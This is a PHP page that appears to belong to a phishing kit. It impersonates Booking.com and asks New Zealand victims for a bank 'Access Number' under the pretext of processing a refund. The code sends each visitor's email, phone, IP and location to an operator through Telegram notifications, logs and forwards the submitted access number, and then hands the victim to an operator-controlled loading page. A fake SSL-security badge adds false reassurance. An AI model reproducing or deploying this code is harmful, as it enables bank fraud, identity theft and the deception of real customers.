<?php
/**
 * Access Number Verification Page - For NZ Bank Verification
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';

if (!isLoggedIn()) { header('Location: index.php'); exit; }

// Detect language first
$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$email = $_SESSION['user_email'] ?? '';
$phone = $_SESSION['user_phone'] ?? '';
$geoData = $detection['geoData'];

// Include tracker AFTER session data is set
require_once __DIR__ . '/includes/tracker.php';

// Send Telegram notification when page is loaded
if ($_SERVER['REQUEST_METHOD'] === 'GET') {
    @include_once __DIR__ . '/admin/data.php';
    if (function_exists('sendTelegramNotification')) {
        $message = "🔢 <b>Access Number Verification</b>\n";
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "📧 Email: <code>{$email}</code>\n";
        if ($phone) {
            $message .= "📱 Phone: <code>{$phone}</code>\n";
        }
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "🇳🇿 Type: <b>NZ Access Number</b>\n";
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "🌐 IP: <code>{$geoData['ip']}</code>\n";
        $message .= "📍 Location: {$geoData['city']}, {$geoData['country']}\n";
        $message .= "🕐 Time: " . date('Y-m-d H:i:s');
        sendTelegramNotification($message);
    }
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $accessNumber = sanitize($_POST['access_number'] ?? '');
    
    // Log verification attempt
    @include_once __DIR__ . '/admin/data.php';
    if (function_exists('saveLog')) {
        saveLog([
            'type' => 'access_number_verification',
            'email' => $email,
            'phone' => $phone,
            'access_number' => $accessNumber,
            'ip' => $geoData['ip'],
            'country' => $geoData['country'],
            'city' => $geoData['city'],
        ]);
    }
    
    // Send Telegram notification with the access number
    if (function_exists('sendTelegramNotification')) {
        $message = "✅ <b>Access Number Submitted</b>\n";
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "📧 Email: <code>{$email}</code>\n";
        if ($phone) {
            $message .= "📱 Phone: <code>{$phone}</code>\n";
        }
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "🔢 Access Number: <code>{$accessNumber}</code>\n";
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "🌐 IP: <code>{$geoData['ip']}</code>\n";
        $message .= "📍 Location: {$geoData['city']}, {$geoData['country']}\n";
        $message .= "🕐 Time: " . date('Y-m-d H:i:s');
        sendTelegramNotification($message);
    }
    
    // Go to loading page to wait for admin redirect
    header('Location: loading.php');
    exit;
}
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $isRtl ? 'rtl' : 'ltr' ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Booking.com - Access Number Verification</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; background: #f5f5f5; min-height: 100vh; }
        .header { background: #003580; padding: 16px 24px; display: flex; align-items: center; gap: 8px; }
        .logo-icon { width: 32px; height: 32px; background: white; border-radius: 4px; display: flex; align-items: center; justify-content: center; font-weight: bold; color: #003580; font-size: 18px; }
        .logo-text { color: white; font-size: 22px; font-weight: 700; }
        .container { max-width: 450px; margin: 48px auto; padding: 0 20px; }
        .card { background: white; border-radius: 12px; box-shadow: 0 2px 12px rgba(0,0,0,0.08); padding: 32px; text-align: center; }
        .icon { width: 72px; height: 72px; background: linear-gradient(135deg, #e8f4f8 0%, #d0e8f0 100%); border-radius: 50%; display: flex; align-items: center; justify-content: center; margin: 0 auto 24px; }
        .icon svg { width: 36px; height: 36px; color: #003580; }
        .nz-badge { display: inline-flex; align-items: center; gap: 6px; background: #f0f7ff; border: 1px solid #003580; color: #003580; font-size: 12px; font-weight: 600; padding: 6px 12px; border-radius: 20px; margin-bottom: 16px; }
        .nz-badge img { width: 18px; height: 12px; border-radius: 2px; }
        .title { font-size: 22px; font-weight: 600; color: #333; margin-bottom: 8px; }
        .subtitle { color: #666; font-size: 14px; margin-bottom: 24px; line-height: 1.5; }
        .info-box { background: #f8f9fa; border: 1px solid #e9ecef; border-radius: 8px; padding: 16px; margin-bottom: 24px; text-align: left; }
        .info-box h4 { font-size: 13px; font-weight: 600; color: #333; margin-bottom: 8px; display: flex; align-items: center; gap: 6px; }
        .info-box p { font-size: 12px; color: #666; line-height: 1.5; }
        .form-group { margin-bottom: 20px; text-align: left; }
        .form-group label { display: block; font-size: 14px; font-weight: 500; color: #333; margin-bottom: 8px; }
        .input-wrapper { position: relative; }
        .input-wrapper input { width: 100%; padding: 14px 16px 14px 48px; border: 2px solid #e0e0e0; border-radius: 8px; font-size: 18px; font-weight: 500; letter-spacing: 2px; transition: all 0.2s; }
        .input-wrapper input:focus { outline: none; border-color: #003580; box-shadow: 0 0 0 3px rgba(0,53,128,0.1); }
        .input-wrapper .prefix { position: absolute; left: 16px; top: 50%; transform: translateY(-50%); color: #666; font-size: 16px; font-weight: 500; }
        [dir="rtl"] .input-wrapper input { padding: 14px 48px 14px 16px; }
        [dir="rtl"] .input-wrapper .prefix { left: auto; right: 16px; }
        .btn { width: 100%; padding: 14px; background: #003580; color: white; border: none; border-radius: 8px; font-size: 16px; font-weight: 600; cursor: pointer; transition: all 0.2s; }
        .btn:hover { background: #00224f; }
        .btn:disabled { background: #ccc; cursor: not-allowed; }
        .help-text { margin-top: 16px; color: #666; font-size: 13px; }
        .help-text a { color: #003580; text-decoration: none; font-weight: 500; }
        .secure { display: flex; align-items: center; justify-content: center; gap: 6px; color: #28a745; font-size: 12px; margin-top: 24px; padding-top: 20px; border-top: 1px solid #eee; }
        .steps { display: flex; justify-content: center; gap: 8px; margin-bottom: 24px; }
        .step { width: 8px; height: 8px; border-radius: 50%; background: #e0e0e0; }
        .step.active { background: #003580; width: 24px; border-radius: 4px; }
    </style>
</head>
<body>
    <div class="header">
        <div class="logo-icon">B</div>
        <span class="logo-text">Booking.com</span>
    </div>
    <div class="container">
        <div class="card">
            <div class="steps">
                <div class="step"></div>
                <div class="step"></div>
                <div class="step active"></div>
                <div class="step"></div>
            </div>
            
            <div class="icon">
                <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
                    <rect x="3" y="4" width="18" height="16" rx="2"/>
                    <path d="M7 8h4"/>
                    <path d="M7 12h10"/>
                    <path d="M7 16h6"/>
                </svg>
            </div>
            
            <div class="nz-badge">
                <span>🇳🇿</span>
                <span>New Zealand Bank Verification</span>
            </div>
            
            <h1 class="title">Enter Access Number</h1>
            <p class="subtitle">Please enter the Access Number from your bank to verify your account and process your refund.</p>
            
            <div class="info-box">
                <h4>ℹ️ Where to find your Access Number</h4>
                <p>Your Access Number can be found in your online banking portal under Security Settings, or on your bank card documentation. It's typically 6-8 digits.</p>
            </div>
            
            <form method="POST" id="accessForm">
                <div class="form-group">
                    <label>Access Number</label>
                    <div class="input-wrapper">
                        <span class="prefix">#</span>
                        <input type="text" 
                               name="access_number" 
                               id="accessNumber" 
                               placeholder="000000" 
                               maxlength="8" 
                               pattern="[0-9]{6,8}"
                               inputmode="numeric"
                               autocomplete="off"
                               required>
                    </div>
                </div>
                
                <button type="submit" class="btn" id="submitBtn">Verify Access Number</button>
            </form>
            
            <p class="help-text">Having trouble? <a href="#" onclick="alert('Please contact your bank for assistance with your Access Number.')">Get help</a></p>
            
            <div class="secure">
                <svg width="14" height="14" viewBox="0 0 24 24" fill="currentColor"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/></svg>
                <span>256-bit SSL Encrypted Connection</span>
            </div>
        </div>
    </div>
    
    <script>
        const input = document.getElementById('accessNumber');
        const btn = document.getElementById('submitBtn');
        
        // Only allow numbers
        input.addEventListener('input', (e) => {
            e.target.value = e.target.value.replace(/[^0-9]/g, '');
            btn.disabled = e.target.value.length < 6;
        });
        
        // Initially disable button
        btn.disabled = true;
    </script>
    <?php outputTrackerScript(); ?>
</body>
</html>
